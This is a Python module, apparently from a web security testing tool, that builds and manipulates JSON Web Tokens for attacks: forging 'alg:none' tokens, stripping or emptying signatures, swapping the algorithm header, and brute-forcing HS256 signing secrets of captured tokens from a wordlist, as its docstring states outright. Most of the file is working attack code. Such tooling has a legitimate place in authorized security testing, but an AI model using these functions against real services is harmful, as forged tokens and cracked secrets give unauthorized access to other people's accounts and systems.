"""JWT utilities: decode/encode/sign + HS256 dictionary brute.

No third-party JWT library — we need surgical control over header,
payload, and signature bytes to craft attacks (alg:none, empty sig,
truncated sig, etc.). Standard libs would refuse to produce malformed
tokens. We produce them on purpose.
"""
from __future__ import annotations

import base64
import hashlib
import hmac
import json
from dataclasses import dataclass
from typing import Any


def _b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode("ascii")


def _b64url_decode(data: str) -> bytes:
    pad = 4 - len(data) % 4
    if pad != 4:
        data = data + "=" * pad
    return base64.urlsafe_b64decode(data.encode("ascii"))


@dataclass
class JWT:
    header: dict[str, Any]
    payload: dict[str, Any]
    signature: bytes
    raw: str

    @property
    def alg(self) -> str:
        return str(self.header.get("alg", ""))

    @property
    def kid(self) -> str | None:
        v = self.header.get("kid")
        return str(v) if v is not None else None

    def to_string(self) -> str:
        return self.raw


def decode_jwt(token: str) -> JWT:
    parts = token.split(".")
    if len(parts) < 2:
        raise ValueError("not a JWT (need >= 2 segments)")
    header = json.loads(_b64url_decode(parts[0]))
    try:
        payload = json.loads(_b64url_decode(parts[1]))
    except (json.JSONDecodeError, ValueError):
        payload = {}
    signature = _b64url_decode(parts[2]) if len(parts) >= 3 and parts[2] else b""
    return JWT(header=header, payload=payload, signature=signature, raw=token)


def encode_jwt(
    header: dict[str, Any],
    payload: dict[str, Any],
    signature: bytes | None = None,
) -> str:
    h = _b64url_encode(json.dumps(header, separators=(",", ":"), sort_keys=True).encode())
    p = _b64url_encode(json.dumps(payload, separators=(",", ":"), sort_keys=True).encode())
    s = _b64url_encode(signature) if signature else ""
    return f"{h}.{p}.{s}"


def sign_hs(
    header: dict[str, Any], payload: dict[str, Any],
    secret: bytes | str, alg: str = "HS256",
) -> str:
    if isinstance(secret, str):
        secret = secret.encode("utf-8")
    digest_mod = {"HS256": hashlib.sha256, "HS384": hashlib.sha384,
                  "HS512": hashlib.sha512}[alg]
    h = _b64url_encode(json.dumps(header, separators=(",", ":"), sort_keys=True).encode())
    p = _b64url_encode(json.dumps(payload, separators=(",", ":"), sort_keys=True).encode())
    signing_input = f"{h}.{p}".encode()
    sig = hmac.new(secret, signing_input, digest_mod).digest()
    return f"{h}.{p}.{_b64url_encode(sig)}"


def sign_none(header: dict[str, Any], payload: dict[str, Any]) -> str:
    hdr = dict(header)
    hdr["alg"] = "none"
    return encode_jwt(hdr, payload, signature=b"")


def strip_signature(token: str) -> str:
    parts = token.split(".")
    return f"{parts[0]}.{parts[1]}."


def replace_alg(token: str, new_alg: str) -> str:
    j = decode_jwt(token)
    new_header = dict(j.header)
    new_header["alg"] = new_alg
    return encode_jwt(new_header, j.payload, signature=b"")


def brute_hs256(
    token: str, wordlist: list[str], max_tries: int = 100_000,
) -> str | None:
    """Try to find the HS256 secret for a captured token.

    Returns the secret if any word in the wordlist verifies the signature.
    """
    parts = token.split(".")
    if len(parts) != 3:
        return None
    header, payload, sig_b64 = parts
    signing_input = f"{header}.{payload}".encode("ascii")
    try:
        target = _b64url_decode(sig_b64)
    except Exception:
        return None
    for i, word in enumerate(wordlist):
        if i >= max_tries:
            break
        secret = word.encode("utf-8")
        if hmac.compare_digest(
            hmac.new(secret, signing_input, hashlib.sha256).digest(),
            target,
        ):
            return word
    return None
